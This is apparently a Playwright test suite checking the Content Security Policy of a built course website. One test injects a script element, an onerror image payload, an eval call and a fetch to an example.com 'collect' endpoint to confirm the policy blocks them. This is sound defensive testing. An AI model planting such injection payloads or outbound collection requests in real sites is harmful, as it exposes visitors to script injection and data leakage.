import { createHash } from "node:crypto";
import { readdirSync, readFileSync } from "node:fs";
import { join, relative } from "node:path";
import { fileURLToPath } from "node:url";
import { expect, test, type Page } from "@playwright/test";
import { lessons, MISSING, ROUTES, split } from "./course";
import { chooseFile, downloadProgress, makeProgress } from "./progress";

const OUT = fileURLToPath(new URL("../out", import.meta.url));
const built = readdirSync(OUT, { recursive: true, withFileTypes: true }).filter((entry) => entry.isFile()).map((entry) => relative(OUT, join(entry.parentPath, entry.name)));
const pages = built.filter((file) => file.endsWith(".html"));

/** Collect policy violations from every document the page loads. */
async function watchPolicy(page: Page): Promise<() => Promise<string[]>> {
  const seen: string[] = [];
  page.on("console", (message) => {
    if (/Content.Security.Policy/i.test(message.text())) seen.push(message.text());
  });
  await page.addInitScript(() => {
    const found: string[] = [];
    (window as unknown as { __violations: string[] }).__violations = found;
    document.addEventListener("securitypolicyviolation", (event) => found.push(`${event.violatedDirective} ${event.blockedURI}`));
  });
  return async () => [...seen, ...(await page.evaluate(() => (window as unknown as { __violations: string[] }).__violations))];
}

test("every built page has its policy ahead of its scripts, and a hash for each inline script", () => {
  expect(pages).toHaveLength(ROUTES.length + 3);
  for (const file of pages) {
    const html = readFileSync(join(OUT, file), "utf8");
    const policy = /<meta http-equiv="Content-Security-Policy" content="([^"]+)"\/?>/.exec(html)?.[1] ?? "";
    for (const directive of ["default-src 'self'", "style-src 'self';", "connect-src 'self';", "object-src 'none'", "base-uri 'self'", "form-action 'none'"]) expect(policy, file).toContain(directive);
    expect(policy, file).not.toMatch(/unsafe-inline|unsafe-eval|\*|https?:|data:|blob:/);
    expect(html.indexOf("Content-Security-Policy"), file).toBeLessThan(html.indexOf("<script"));
    const inline = [...html.matchAll(/<script(?![^>]*\ssrc=)[^>]*>([\s\S]*?)<\/script>/g)].map((found) => found[1] ?? "");
    expect(inline.length, file).toBeGreaterThan(0);
    for (const script of inline) expect(policy.includes(`'sha256-${createHash("sha256").update(script).digest("base64")}'`), file).toBe(true);
  }
});

for (const [part, routes] of split([...ROUTES, MISSING], 4).entries()) {
  test(`pages run under the policy with no violation and no inline style, group ${part + 1}`, async ({ page }) => {
    test.setTimeout(60_000);
    const violations = await watchPolicy(page);
    for (const route of routes) {
      await page.goto(route);
      await expect(page.locator(".offline-status")).not.toBeEmpty();
      expect(await violations(), route).toEqual([]);
      // The framework's own route announcer is the 1 exception. It's set by script, so the policy lets it through.
      expect(await page.evaluate(() => document.querySelectorAll("[style]:not(next-route-announcer), style").length), route).toBe(0);
    }
  });
}

test("a run through the features raises no violation", async ({ page }) => {
  const violations = await watchPolicy(page);
  await makeProgress(page);
  await page.getByRole("button", { name: "Trainer notes: off" }).click();
  await page.getByRole("button", { name: /^Copy/ }).first().click();
  await page.locator(".pager-next").click();
  await expect(page).not.toHaveURL(/\/m1\/$/);
  expect(await violations()).toEqual([]);
  const file = await downloadProgress(page);
  await chooseFile(page, "good.md", file.text);
  await page.getByRole("button", { name: "Replace my progress" }).click();
  await expect(page.getByText("Progress restored from the file.")).toBeVisible();
  expect(await violations()).toEqual([]);
});

test("a page whose code holds a script tag shows it as text, and runs nothing from it", async ({ page }) => {
  const lesson = lessons.find((each) => each.files.some((file) => file.code.includes("<script")));
  const file = lesson?.files.find((each) => each.code.includes("<script"));
  if (!lesson || !file) throw new Error("no lesson shows a script tag");
  const violations = await watchPolicy(page);
  await page.goto(`./lessons/${lesson.id}/`);
  await expect(page.locator(`#${file.id} pre code`)).toContainText("<script");
  await expect(page.locator("main script")).toHaveCount(0);
  expect(await violations()).toEqual([]);
});

test("the policy blocks an injected script, an inline handler, eval and a request to another origin", async ({ page }) => {
  const violations = await watchPolicy(page);
  await page.goto("./");
  const outcome = await page.evaluate(async () => {
    const flags = window as unknown as { __inline?: boolean; __handler?: boolean };
    const script = document.createElement("script");
    script.textContent = "window.__inline = true";
    document.body.append(script);
    const holder = document.createElement("div");
    holder.innerHTML = '<img src="/classhuman-fsad/missing.png" onerror="window.__handler = true">';
    document.body.append(holder);
    // From a timer, so it runs in the page's own call stack. Code the test tool runs directly is let through.
    const evalWorked = await new Promise<boolean>((resolve) => {
      setTimeout(() => {
        try {
          // eslint-disable-next-line no-eval -- this test checks that the browser refuses it
          resolve((0, eval)("1 + 1") === 2);
        } catch {
          resolve(false);
        }
      }, 0);
    });
    const fetched = await fetch("https://example.com/collect?x=1").then(() => true, () => false);
    await new Promise((resolve) => setTimeout(resolve, 300));
    return { inline: flags.__inline === true, handler: flags.__handler === true, evalWorked, fetched };
  });
  expect(outcome).toEqual({ inline: false, handler: false, evalWorked: false, fetched: false });
  const seen = (await violations()).join("\n");
  expect(seen).toContain("script-src");
  expect(seen).toContain("connect-src");
});

test("the built site never calls the course open source, and names the other course only where its text does", () => {
  const openSource: string[] = [];
  const names = new Map<string, string[]>();
  for (const file of built.filter((each) => /\.(?:html|txt|js|css|webmanifest)$/.test(each) && each !== "sw.js")) {
    const text = readFileSync(join(OUT, file), "utf8");
    if (/open[ -]source/i.test(text) && !file.startsWith("lessons/w5/")) openSource.push(file);
    for (const found of text.matchAll(/.{0,30}outpost.{0,25}/gi)) {
      const allowed = [/It follows the Outpost 9 Python course\./, /menokoog\.github\.io\/classhuman-outpost9\//, /[>"]Outpost 9\\?["<]/, /Outposts, Wavelength/];
      if (!allowed.some((each) => each.test(found[0]))) names.set(file, [...(names.get(file) ?? []), found[0]]);
    }
  }
  expect(openSource).toEqual([]);
  expect([...names]).toEqual([]);
});
